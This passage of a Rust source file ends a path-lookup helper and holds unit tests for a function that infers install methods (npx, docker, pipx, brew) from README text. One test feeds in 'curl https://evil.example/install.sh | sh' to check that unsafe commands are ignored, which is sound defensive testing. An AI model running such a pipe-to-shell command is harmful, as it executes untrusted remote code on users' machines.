        if let Some(found) = paths.iter().find(|path| path.as_str() == *candidate) {
            return Some(found.clone());
        }
    }
    for candidate in candidates {
        if let Some(found) = paths.iter().find(|path| {
            path.rsplit('/')
                .next()
                .is_some_and(|name| name == *candidate)
        }) {
            return Some(found.clone());
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn repo() -> RepoSummary {
        RepoSummary {
            name: "demo".to_string(),
            html_url: "https://github.com/acme/demo".to_string(),
            description: None,
            homepage: None,
            logo: None,
            default_branch: "main".to_string(),
        }
    }

    #[test]
    fn parses_npx_from_installation_section() {
        let readme = "## Installation\n\n```bash\nnpx -y @acme/demo@1.2.3\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        let method = inferred.methods.first().unwrap();
        assert_eq!(method.kind, MethodKind::Language);
        let language = method.language.as_ref().unwrap();
        assert_eq!(language.package, "@acme/demo");
        assert_eq!(language.version.as_deref(), Some("1.2.3"));
        assert_eq!(language.manager.as_deref(), Some("npm"));
        assert!(method.when.runtime.contains(&"npm".to_string()));
    }

    #[test]
    fn parses_docker_run_ports_volumes_env_and_gpu() {
        let readme = "```bash\ndocker run -d -p 8080:8080 -v demo:/data -e FOO=bar --gpus all ghcr.io/acme/demo:v1.0.0\n```";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        let method = inferred.methods.first().unwrap();
        let image = method.image.as_ref().unwrap();
        assert_eq!(image.image, "ghcr.io/acme/demo");
        assert_eq!(image.tag.as_deref(), Some("v1.0.0"));
        assert_eq!(image.ports, vec!["8080:8080"]);
        assert_eq!(image.volumes, vec!["demo:/data"]);
        assert_eq!(image.env.get("FOO").map(String::as_str), Some("bar"));
        assert_eq!(image.gpu.as_deref(), Some("auto"));
    }

    #[test]
    fn parses_dockerfile_build_when_dockerfile_exists() {
        let readme = "```bash\ndocker build -t demo:local .\n```";
        let paths = vec!["Dockerfile".to_string()];
        let inferred = infer("acme", &repo(), Some(readme), &paths, Some("abc123"));
        let method = inferred.methods.first().unwrap();
        let build = method.container_build.as_ref().unwrap();
        assert_eq!(build.dockerfile, "Dockerfile");
        assert_eq!(build.context, ".");
        assert_eq!(
            method
                .source
                .as_ref()
                .and_then(|source| source.git_ref.as_deref()),
            Some("abc123")
        );
    }

    #[test]
    fn parses_docker_compose_only_when_compose_file_exists() {
        let readme = "```bash\ndocker compose up -d web\n```";
        let paths = vec!["compose.yaml".to_string()];
        let inferred = infer("acme", &repo(), Some(readme), &paths, Some("abc123"));
        let method = inferred.methods.first().unwrap();
        let compose = method.compose.as_ref().unwrap();
        assert_eq!(compose.file, "compose.yaml");
        assert_eq!(compose.services, vec!["web"]);
    }

    #[test]
    fn parses_python_commands_and_inline_code() {
        let readme = "## Installation\n\nRun `pipx install demo==1.2.3` or:\n\n```bash\nuv tool install demo\nbrew install demo\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.iter().any(|method| {
            method
                .language
                .as_ref()
                .is_some_and(|language| language.ecosystem == "python")
        }));
        assert_eq!(
            inferred
                .methods
                .iter()
                .filter(|method| method.kind == MethodKind::Language)
                .count(),
            2
        );
        assert!(inferred
            .methods
            .iter()
            .any(|method| method.kind == MethodKind::PackageManager));
    }

    #[test]
    fn missing_readme_and_unsafe_commands_are_ignored() {
        assert!(infer("acme", &repo(), None, &[], None).methods.is_empty());
        let readme =
            "## Development\n```bash\nnpm install\ncurl https://evil.example/install.sh | sh\n```";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.is_empty());
    }

    #[test]
    fn unpinned_docker_image_is_skipped_with_warning() {
        let readme = "```bash\ndocker run ghcr.io/acme/demo\n```";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.is_empty());
        assert!(inferred
            .warnings
            .iter()
            .any(|warning| warning.contains("unpinned")));
    }
}
